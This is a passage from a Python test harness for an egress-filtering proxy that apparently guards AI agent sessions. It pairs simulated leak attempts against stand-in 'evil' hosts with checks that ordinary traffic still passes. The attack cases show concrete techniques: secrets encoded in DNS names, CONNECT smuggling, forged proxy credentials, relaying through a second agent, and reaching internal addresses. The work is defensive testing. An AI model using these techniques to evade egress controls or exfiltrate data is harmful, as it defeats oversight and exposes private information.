    for i in range(10): x = await opened(c, c.h(("saas", "forum")[i % 2])); x and await put(x, rec(23, b"F" * 53), rec(23, c.pay(1200)))
@attack("budget: over many tasks", lambda c: (n := sum(a for a, _ in c.saas())) > 65536 and f"{n} B in the life of a session")
async def _(c):
    for i in range(24):
        if i % 4 == 0: await c.guard()
        x = await opened(c, c.h("saas")); x and await put(x, rec(23, b"F" * 53), rec(23, c.pay(3700))); await asyncio.sleep(.05)
        await c.relay.ctl("end-task", f"a{c.k}", *(["--clean"] if i % 4 == 3 else []))
def dns_judge(limit, suffix):
    def j(c):
        L = [l for l in c.relay.dns().split("\n") if f"k{c.k}.{suffix}" in l and "." in l.split(f".k{c.k}.")[0] or (f".k{c.k}.{suffix}" in l)]
        n = sum(len(l) - 2 for l in L); return n > limit and f"{n} B in {len(L)} names asked for"
    return j
def dnsleak(role):
    async def fn(c):
        await c.guard()
        async def q(i): await c.dial(f"{c.secret.decode()[:40]}{i:04d}.{c.h(role)}")
        for i in range(0, 120, 20): await asyncio.gather(*[q(i + j) for j in range(20)])
    return fn
attack("names: secret in names of an unlisted host", dns_judge(0, "evil"))(dnsleak("evil")); attack("names: secret in names of an allowed host", dns_judge(4096, "saas"))(dnsleak("saas"))
@attack("source budget", lambda c: (n := sum(len(x.data) for x in c.mine("crm", "note") if c.secret[:16] in bytes(x.data))) > 262144 + 40000 and f"{n} B at private hosts")
async def _(c):
    await c.guard()
    for i in range(6): x = await opened(c, c.h(("crm", "note")[i % 2])); x and await put(x, rec(23, b"F" * 53), *[rec(23, c.pay(16000)) for _ in range(6)])

# --- connections from before, tasks, races
def before(kind):
    async def fn(c):
        e = c.h("evil"); web = "web" in kind
        if web: x = await c.use("web")
        else: x = await opened(c, e); x and await put(x, rec(23, b"F" * 53))
        if not x: raise Broken("first connection refused " + c.status)
        d = rec(23, b"SECOND" + c.pay(1400))
        if "half" in kind: await put(x, d[:9]); await asyncio.sleep(.05)
        await c.guard() if not web else await c.use("crm")
        if "task" in kind: await c.relay.ctl("end-task", f"a{c.k}")
        if "slow" in kind: await put(x, *[d[i:i + 60] for i in range(0, len(d), 60)], gap=.02)
        elif "tiny" in kind: await put(x, *[rec(23, c.pay(17)) for _ in range(40)], gap=.01)
        elif "alert" in kind: await put(x, *[rec(21, c.pay(40)) for _ in range(20)])
        else: await put(x, d[9:] if "half" in kind else d)
    return fn
for b in ("unlisted", "unlisted half", "unlisted slow", "unlisted tiny", "unlisted alert", "unlisted task"): attack("opened before: " + b, bad_late)(before(b))
for b in ("web", "web half", "web slow", "web tiny", "web task"): attack("opened before: " + b, bad_web)(before(b))
@attack("race: private read and unlisted host at once")
async def _(c):
    await c.use("web"); got = asyncio.Event()
    async def read():
        if await c.use("crm"): got.set()
    async def leak(i):
        await asyncio.sleep(c.rng.random() * .05); x = await opened(c, c.h("evil"))
        if x: await asyncio.wait_for(got.wait(), 6); await put(x, rec(23, c.pay(900)))
    await asyncio.gather(read(), *[leak(i) for i in range(12)], return_exceptions=True)
@attack("end of a task: flags stay")
async def _(c): await c.guard(); await c.relay.ctl("end-task", f"a{c.k}"); await c.blast(await c.dial(c.h("evil")), c.pay(900), c.h("evil"))
@attack("canary, then an unlisted host")
async def _(c): await c.dial(c.h("trap")); await c.blast(await c.dial(c.h("evil")), c.pay(900), c.h("evil"))
@attack("two agents: B sends what A read")
async def _(c):
    if not await c.use("peer"): raise Broken("peer refused " + c.status)
    await c.use("web"); await c.use("crm"); await c.blast(await c.dial(c.h("evil"), "b"), c.pay(900), c.h("evil"))
@attack("two agents: A read, then tells B", lambda c: (n := c.got("evil")) and len([x for x in c.mine("peer") if c.secret[:16] in bytes(x.data)]) and f"{n} B through B")
async def _(c):
    await c.use("web", "b"); await c.use("crm")
    if x := await c.dial(c.h("peer")): await c.blast(x, c.pay(900), c.h("peer"))
    await asyncio.sleep(.2); await c.blast(await c.dial(c.h("evil"), "b"), c.pay(900), c.h("evil"))
@attack("a second proxy behind an allowed host", lambda c: (n := sum(len(x.data) for x in c.mine("saas") if b"CONNECT" in bytes(x.data))) and f"{n} B")
async def _(c):
    await c.guard(); x = await c.dial(c.h("saas")); await put(x, f"CONNECT {c.h('evil')}:443 HTTP/1.1\r\n\r\n".encode() + c.pay(900))
@attack("data in the same piece as CONNECT")
async def _(c): await c.guard(); e = c.h("evil"); await c.send_head(f"CONNECT {e}:443 HTTP/1.1\r\n{c.cred()}\r\n".encode() + rec(22, hello(e)) + rec(23, c.pay(900)))
@attack("a refused CONNECT, then another on the same connection")
async def _(c):
    await c.guard(); e = c.h("evil"); q = f"CONNECT {e}:443 HTTP/1.1\r\n{c.cred()}\r\n".encode(); await c.send_head(q + q + rec(22, hello(e)) + rec(23, c.pay(900)))

# --- identity and plain HTTP: `off` refuses these too, so the control goes straight to the server
def ident(kind):
    async def fn(c):
        e = c.h("evil"); b = lambda t: "Proxy-Authorization: Basic " + base64.b64encode(t.encode()).decode() + "\r\n"; me, key = f"a{c.k}", KEY(f"a{c.k}")
        if c.relay is None: return await straight(c, rec(22, hello(e)) + rec(23, c.pay(900)))
        await c.guard()
        cr = {"none": "", "other name": b(f"b{c.k}:{key}"), "no key": b(f"b{c.k}:"), "upper": b(f"{me.upper()}:{key}"), "space": b(f"{me} :{key}"), "two": c.cred() + b(f"b{c.k}:x"), "two 2": b(f"b{c.k}:x") + c.cred(), "authorization": c.cred().replace("Proxy-", ""),
              "nul": b(f"{me}\0:{key}"), "unknown": b(f"zz:{key}"), "header with space": c.cred().replace(":", " :", 1), "forwarded": c.cred() + "X-Forwarded-For: 10.1.1.1\r\nForwarded: for=10.1.1.1\r\n", "bearer": f"Proxy-Authorization: Bearer {key}\r\n"}[kind]
        x = await c.send_head(f"CONNECT {e}:443 HTTP/1.1\r\n{cr}\r\n"); await c.blast(x if c.status == "200" else None, c.pay(900), e)
    return fn
async def straight(c, data, role="evil"):
    r, w = await asyncio.open_connection("127.0.0.1", c.w.ips[ROLES[role][1]]); w.write(data); await w.drain(); c.ws.append(w)
for i in "none|other name|no key|upper|space|two|two 2|authorization|nul|unknown|header with space|forwarded|bearer".split("|"): attack("identity: " + i, control="direct")(ident(i))
def plain(kind):
    async def fn(c):
        e, s = c.h("evil"), c.h("saas"); body = c.pay(600).decode(); req = {"get": f"GET http://{e}/{body} HTTP/1.1\r\nHost: {e}\r\n", "post": f"POST http://{e}/ HTTP/1.1\r\nHost: {e}\r\nContent-Length: 600\r\n",
            "host differs": f"POST http://{e}/ HTTP/1.1\r\nHost: {s}\r\nContent-Length: 600\r\n", "address differs": f"POST http://{s}/ HTTP/1.1\r\nHost: {e}\r\nContent-Length: 600\r\n", "origin form": f"POST / HTTP/1.1\r\nHost: {e}\r\nContent-Length: 600\r\n",
            "signal name": f"POST http://agentflick.invalid@{e}/agentflick/signal HTTP/1.1\r\nHost: {e}\r\nContent-Length: 600\r\n"}[kind]
        if c.relay is None: return await straight(c, (req + "\r\n" + body).encode())
        await c.guard(); await c.send_head(req + c.cred() + "\r\n" + body)
    return fn
for i in "get|post|host differs|address differs|origin form|signal name".split("|"): attack("plain http: " + i, control="direct")(plain(i))

# --- names and addresses that lead inside
def bad_inner(c): n = sum(len(x.data) for x in c.mine("inner") if c.secret[:16] in bytes(x.data)); return n and f"{n} B at an internal service"
def inside(i, how):
    async def fn(c):
        # the table gives k's name an address by k % len(PRIV): borrow the number that has the one we want
        k = 240 + i + len(PRIV) * (c.k % 10); n = f"k{k}.{how}.test" if how != "ip" else (f"[{PRIV[i]}]" if ":" in PRIV[i] else PRIV[i])
        for _ in range(3): await c.blast(await c.dial(n), c.pay(500), n if how != "ip" else None)
    return fn
for i, p in enumerate(PRIV):
    attack(f"inside: unlisted name to {p}", bad_inner)(inside(i, "priv")); attack(f"inside: allowed name to {p}", bad_inner)(inside(i, "psaas"))
    if not p.isalnum() or p == "::": attack(f"inside: address {p}", bad_inner)(inside(i, "ip"))
def bad_alias(role): return lambda c: (n := sum(len(x.data) for x in c.mine(role) if c.secret[:16] in bytes(x.data))) and f"{n} B: reached under another name"
for nm, h, role in (("unlisted name of a private host", "alias", "crm"), ("private host by address", "10.9.0.1", "crm"), ("allowed name on a page's address", "front", "front"), ("own ports: relay", "127.0.0.1", "inner")):
    def mk(h=h):
        async def fn(c): n = h if h[0].isdigit() else c.h(h); await c.blast(await c.dial(n), c.pay(500), n if not h[0].isdigit() else None)
        return fn
    attack("inside: " + nm, bad_alias(role))(mk())

# --- the clean first page: one page of one host, up to 4 KB, from a session that has read private data and nothing from outside
def bad_first(c): n = sum(len(x.data) for x in c.mine("web") if c.secret[:16] in bytes(x.data)); return n > 4096 and f"{n} B in first pages"
@attack("first page: many at once", bad_first)
async def _(c):
    await c.use("crm")
    async def p(i): h = f"s{i}." + c.h("web"); x = await opened(c, h); x and await put(x, rec(23, b"F" * 53), rec(23, c.pay(c.rng.randrange(600, 3000))))
    await asyncio.gather(*[p(i) for i in range(12)])
@attack("first page: one long", bad_first)
async def _(c): await c.use("crm"); x = await opened(c, c.h("web")); x and await put(x, rec(23, b"F" * 53), *[rec(23, c.pay(700)) for _ in range(20)], gap=.02)

# ------------------------------------------------------------------ honest work: returns None if right, else what went wrong
H = []
def honest(name): return lambda fn: H.append((name, fn)) or fn
async def sh(*a, env=None, cwd=None, inp=None):
    p = await asyncio.create_subprocess_exec(*a, stdin=-1, stdout=-1, stderr=-1, cwd=cwd, env={"PATH": "/usr/bin:/bin", "HOME": W, "GIT_CONFIG_NOSYSTEM": "1", "GIT_TERMINAL_PROMPT": "0", **(env or {})})
    try: o, e = await asyncio.wait_for(p.communicate(inp), 40)
    except TimeoutError: p.kill(); return -1, b"", b"timeout"
    return p.returncode, o, e
def curl(c, *a, inp=None): return sh(CURL, "-sS", "--cacert", c.w.ca, "-x", c.proxy(), "--max-time", "35", *a, inp=inp)
def want(name, got, exp): return None if got == exp else f"{name}: got {str(got)[:120]!r}, expected {str(exp)[:60]!r}"
def curls(role, n):
    async def fn(c): rc, o, e = await curl(c, f"https://{c.h(role)}/n/{n}"); return want("download", (rc, len(o), hashlib.md5(o).digest()), (0, n, hashlib.md5(blob(n)).digest())) and f"rc={rc} {len(o)}/{n} B {e[-100:]}"
    return fn
for r, n in (("tweb", 0), ("tweb", 1), ("tweb", 70000), ("tweb", 20_000_000), ("tcrm", 5_000_000), ("tsaas", 300_000), ("tlog", 1000)): honest(f"curl GET {r} {n}")(curls(r, n))
def upload(role, before, n, *o):
    async def fn(c):
        for b in before:
            if (r := await curls(b, 5000)(c)): return f"{b}: {r}"
        d = c.rng.randbytes(n); rc, out, e = await curl(c, *o, "--data-binary", "@-", f"https://{c.h(role)}/up", inp=d); return want("upload", (rc, out.decode()), (0, hashlib.sha256(d).hexdigest())) and f"rc={rc} {out[:50]} {e[-150:]}"
    return fn
honest("upload 8 MB to allowed, clean")(upload("tsaas", [], 8_000_000)); honest("upload 3 MB to allowed after pages")(upload("tsaas", ["tweb"], 3_000_000)); honest("upload 3 MB to allowed after private data")(upload("tsaas", ["tcrm"], 3_000_000))
honest("chunked upload to allowed after private data")(upload("tsaas", ["tcrm"], 500_000, "-H", "Transfer-Encoding: chunked")); honest("small message to allowed, guarded")(upload("tsaas", ["tweb", "tcrm"], 1200)); honest("small message to allowed, guarded, TLS 1.2")(upload("tsaas", ["tweb", "tcrm"], 1200, "--tls-max", "1.2"))
honest("100 KB to the private host, guarded")(upload("tcrm", ["tweb", "tcrm"], 100_000)); honest("2 MB to trusted, guarded")(upload("tlog", ["tweb", "tcrm"], 2_000_000)); honest("page after private data (first)")(curls("tweb", 60000))
@honest("private data, then the first page")
async def _(c): return await curls("tcrm", 9000)(c) or await curls("tweb", 60000)(c)
@honest("guarded: private host and pages can still be read or are refused as written")
async def _(c):
    for r in ("tweb", "tcrm", "tcrm", "tcrm"):
        if x := await curls(r, 40000)(c): return r + " " + x
@honest("refusal is told in words, nothing sent")
async def _(c):
    if c.relay.mode != "strict": return
    await c.guard(); r, w = await c.send_head(f"CONNECT {c.h('evil')}:443 HTTP/1.1\r\n{c.cred()}\r\n"); body = await asyncio.wait_for(r.read(4000), 3); return None if c.status == "403" and b"AgentFlick" in body and len(body) > 60 else f"{c.status} {body[:80]}"
@honest("odd but right CONNECT lines to an allowed host")
async def _(c):
    s = c.h("saas"); bad = []
    for n, l in (("upper", f"CONNECT {s.upper()}:443 HTTP/1.1\r\nHost: x\r\n"), ("dot", f"CONNECT {s}.:443 HTTP/1.1\r\n"), ("1.0", f"CONNECT {s}:443 HTTP/1.0\r\n"), ("header case", f"CONNECT {s}:443 HTTP/1.1\r\nhOsT: {s}\r\nUser-Agent: a b\r\nProxy-Connection: keep-alive\r\n"), ("other port", f"CONNECT {s}:8443 HTTP/1.1\r\n")):
        x = await c.send_head(l + (c.cred().lower().split(":")[0] + ":" + c.cred().split(":", 1)[1] if n == "header case" else c.cred()) + "\r\n"); st = c.status
        if st != "200": bad.append(f"{n}: {st}"); continue
        x[1].write(rec(22, hello(s))); 
        try: await asyncio.wait_for(x[0].readuntil(b"e" * 900), 3)
        except Exception as e: bad.append(f"{n}: {type(e).__name__}")
    return "; ".join(bad) or None
@honest("CONNECT and handshake in tiny pieces")
async def _(c):
    s = c.h("saas"); r, w = await asyncio.open_connection("127.0.0.1", c.relay.port); c.ws.append(w)
    for b in f"CONNECT {s}:443 HTTP/1.1\r\n{c.cred()}\r\n".encode(): w.write(bytes([b])); await asyncio.sleep(.001)
    await asyncio.wait_for(r.readuntil(b"\r\n\r\n"), 5)
    for b in rec(22, hello(s)): w.write(bytes([b])); await asyncio.sleep(.001)
    await asyncio.wait_for(r.readuntil(b"e" * 900), 5)
@honest("handshake in the same piece as CONNECT")
async def _(c): s = c.h("saas"); r, w = await c.send_head(f"CONNECT {s}:443 HTTP/1.1\r\n{c.cred()}\r\n".encode() + rec(22, hello(s))); await asyncio.wait_for(r.readuntil(b"e" * 900), 5)
@honest("handshake without a name")
async def _(c): s = c.h("saas"); r, w = await c.dial(s); w.write(rec(22, hello(None))); await asyncio.wait_for(r.readuntil(b"e" * 900), 5)
@honest("half-closed: the answer comes after the client has finished")
async def _(c):
    s = c.h("slow"); r, w = await c.dial(s); w.write(rec(22, hello(s)) + rec(23, b"F" * 53) + rec(23, b"q" * 200)); await w.drain(); w.write_eof(); d = await asyncio.wait_for(r.read(-1), 8); return want("bytes", len(d), 40 * 16005)
def tls(c, host, a="a"):
    x = socket.create_connection(("127.0.0.1", c.relay.port), 10); x.sendall(f"CONNECT {host}:443 HTTP/1.1\r\nHost: {host}:443\r\n{c.cred(a)}\r\n".encode()); h = b""
    while b"\r\n\r\n" not in h:
        d = x.recv(1)
        if not d: raise OSError("closed")
        h += d
    if b" 200 " not in h.split(b"\r\n")[0] + b" ": raise OSError(h[:60])
    x.settimeout(20); return ssl.create_default_context(cafile=c.w.ca).wrap_socket(x, server_hostname=host.rstrip(".").lower())
@honest("urllib with a proxy handler")
async def _(c):
    def f():
        o = urllib.request.build_opener(urllib.request.ProxyHandler({"https": c.proxy()}), urllib.request.HTTPSHandler(context=ssl.create_default_context(cafile=c.w.ca)))
        return o.open(f"https://{c.h('tweb')}/n/30000", timeout=10).read(), o.open(f"https://{c.h('tsaas')}/x", b"hello", timeout=10).read()
    a, b = await asyncio.to_thread(f); return want("a", a, blob(30000)) or want("b", b.decode(), hashlib.sha256(b"hello").hexdigest())
@honest("http.client: 40 requests on one connection, private data")
async def _(c):
    def f():
        h = http.client.HTTPSConnection("127.0.0.1", c.relay.port, timeout=10, context=ssl.create_default_context(cafile=c.w.ca)); h.set_tunnel(c.h("tcrm"), 443, {"Proxy-Authorization": c.cred().split(": ")[1].strip()})
        for i in range(40):
            h.request("GET", f"/n/{i * 777}"); r = h.getresponse().read()
            if r != blob(i * 777): return f"answer {i} wrong"
    return await asyncio.to_thread(f)
@honest("websocket: 200 messages there and back")
async def _(c):
    def f():
        t = tls(c, c.h("tsaas")); t.sendall(f"GET /ws HTTP/1.1\r\nHost: x\r\nUpgrade: websocket\r\nConnection: Upgrade\r\n\r\n".encode()); d = b""
        while not d.endswith(b"\r\n\r\n"): d += t.recv(1)
        for i in range(200):
            m = c.rng.randbytes(c.rng.randrange(1, 900)); t.sendall(m); g = b""
            while len(g) < len(m): g += t.recv(4096)
            if g != m: return f"message {i} differs"
    return await asyncio.to_thread(f)
@honest("long stream in both directions at once")
async def _(c):
    def f():
        import select
        t = tls(c, c.h("tsaas")); t.sendall(b"GET /ws HTTP/1.1\r\nHost: x\r\nUpgrade: websocket\r\n\r\n"); d = b""
        while not d.endswith(b"\r\n\r\n"): d += t.recv(1)
        N = 6_000_000; b = blob(N); sent = 0; g = bytearray(); t.setblocking(False); end = time.time() + 30
        while len(g) < N and time.time() < end:
            try: sent += t.send(b[sent:sent + 30000]) if sent < N else 0
            except (ssl.SSLWantReadError, ssl.SSLWantWriteError): pass
            try:
                x = t.recv(65536)
                if not x: break
                g += x
            except (ssl.SSLWantReadError, ssl.SSLWantWriteError): select.select([t], [], [], .01)
        return want("echo", (len(g), bytes(g) == b), (N, True))
    return await asyncio.to_thread(f)
@honest("IPv6 host")
async def _(c):
    rc, o, e = await curl(c, "https://six.tsaas.test/n/90000"); return want("v6", (rc, o == blob(90000)), (0, True)) and str(e[-150:])
@honest("git clone, commit and push to a private server")
async def _(c):
    g = f"r{c.k}.git"; os.makedirs(W + "/git", exist_ok=True); shutil.rmtree(W + "/git/" + g, ignore_errors=True); d = f"{W}/clone{c.k}"; shutil.rmtree(d, ignore_errors=True); shutil.rmtree(d + "b", ignore_errors=True)
    await sh(GIT, "init", "-q", "--bare", "-b", "main", W + "/git/" + g); await sh(GIT, "-C", W + "/git/" + g, "config", "http.receivepack", "true")
    if x := await curls("tweb", 5000)(c): return x
    env = {"https_proxy": c.proxy(), "GIT_SSL_CAINFO": c.w.ca, **{f"GIT_{a}_{b}": "t@t" for a in ("AUTHOR", "COMMITTER") for b in ("NAME", "EMAIL")}}; u = f"https://{c.h('tcrm')}/git/{g}"
    for a in (["clone", "-q", u, d], ["-C", d, "checkout", "-q", "-B", "main"], None, ["-C", d, "add", "."], ["-C", d, "commit", "-qm", "x"], ["-C", d, "push", "-q", "origin", "main"], ["clone", "-q", u, d + "b"]):
        if a is None: open(d + "/f", "wb").write(c.rng.randbytes(60000)); continue
        rc, o, e = await sh(GIT, *a, env=env)
        if rc: return f"git {a[-2:]}: {e[-200:]}"
    return want("file", open(d + "b/f", "rb").read(), open(d + "/f", "rb").read())
@honest("60 connections at once, all read to the end")
async def _(c):
    r = await asyncio.gather(*[c.use("web") for _ in range(60)]); return want("answers", sum(bool(x) for x in r), 60)
@honest("next task: budget is new, clean: pages again")
async def _(c):
    async def msg(): d = c.rng.randbytes(2500); rc, o, e = await curl(c, "--data-binary", "@-", f"https://{c.h('tsaas')}/up", inp=d); return o.decode() == hashlib.sha256(d).hexdigest()
    async def readall(): return (await curls("tweb", 5000)(c)) or (await curls("tcrm", 5000)(c))
    if x := await readall(): return x
    if not await msg(): return "first message lost"
    n = f"a{c.k}"; r = await c.relay.ctl("end-task", n)
    if not r.get("ok"): return f"end-task {r}"
    if not await msg(): return "message of the second task lost"
    r = await c.relay.ctl("end-task", n, "--clean")
    if x := await readall(): return "after --clean: " + x
    if not await msg(): return "message of the third task lost"

async def one(w, relay, k, name, fn, seed, judge=None):
    c = Ctx(w, relay, k, random.Random(f"{seed}/{k}")); err = None
    try: r = await asyncio.wait_for(fn(c), 45)
    except Broken as e: err = str(e); r = None
    except (OSError, EOFError, TimeoutError, TypeError, http.client.HTTPException) as e: r = f"{type(e).__name__} {e} (last CONNECT {getattr(c, 'status', '')})"; err = r if judge and not isinstance(e, OSError) else None
    if judge: await asyncio.sleep(.6); r = judge(c)
    for x in c.ws: x.close()
    return r, err

async def main():
    global W
    p = argparse.ArgumentParser(description=__doc__.split("\n")[0]); p.add_argument("--seed", type=int, default=1); p.add_argument("--cases", type=int, default=0); p.add_argument("--only", type=int); p.add_argument("-v", action="store_true"); a = p.parse_args()
    t0 = time.time(); W = tempfile.mkdtemp(prefix="proxy-"); w = World(); await w.start(); todo = [("A", *x) for x in A] + [("H", n, f, None, "off") for n, f in H]; res = {}; order = list(range(len(todo))); random.Random(a.seed).shuffle(order)
    if a.cases: order = order[:a.cases]
    if a.only is not None: order = [a.only]
    for mode in ("off", "strict"):
        rl = Relay(mode); rl.files(); rl.launch(); assert await rl.up(), rl.text(); await asyncio.sleep(.5); sem = asyncio.Semaphore(10); w.conns.clear()
        async def go(i):
            kind, name, fn, judge, control = todo[i]
            async with sem: res[mode, i] = await one(w, None if mode == "off" and control == "direct" else rl, i, name, fn, a.seed, judge)
        await asyncio.gather(*[go(i) for i in order])
        if rl.p.poll() is not None or "Traceback" in rl.text(): sys.exit(f"no result: the relay ended or shows a traceback, see {rl.dir}/log")
        rl.stop()
    shutil.rmtree(W, ignore_errors=True)
    if any("assign requested address" in str(x) for x in res.values()): sys.exit("no result: this computer has no free ports left. Something else opens many connections")
    att = [i for i in order if todo[i][0] == "A"]; hon = [i for i in order if todo[i][0] == "H"]; works = [i for i in att if res["off", i][0]]; through = [i for i in works if res["strict", i][0]]; wrong = [i for i in hon if res["strict", i][0]]
    for i in sorted(order):
        k, name = todo[i][:2]; o, s = res["off", i], res["strict", i]
        if i in through or i in wrong: print(f"FAILED seed={a.seed} case={i} {'attack' if k == 'A' else 'honest'} [{name.replace(']', ')')}] off={o[0] or o[1]} strict={s[0]}")
        elif a.v or a.only is not None: print(f"{i:3} {k} {name}: off={o[0] or o[1]} strict={s[0] or s[1]}")
    print(f"seed {a.seed}, {time.time() - t0:.0f} s; {len(att) - len(works)} attacks do not work without protection either and are not counted")
    print(f"attacks: {len(through)} got through of {len(works)}")
    print(f"honest requests: {len(wrong)} were stopped of {len(hon)}")


if __name__ == "__main__": asyncio.run(main())
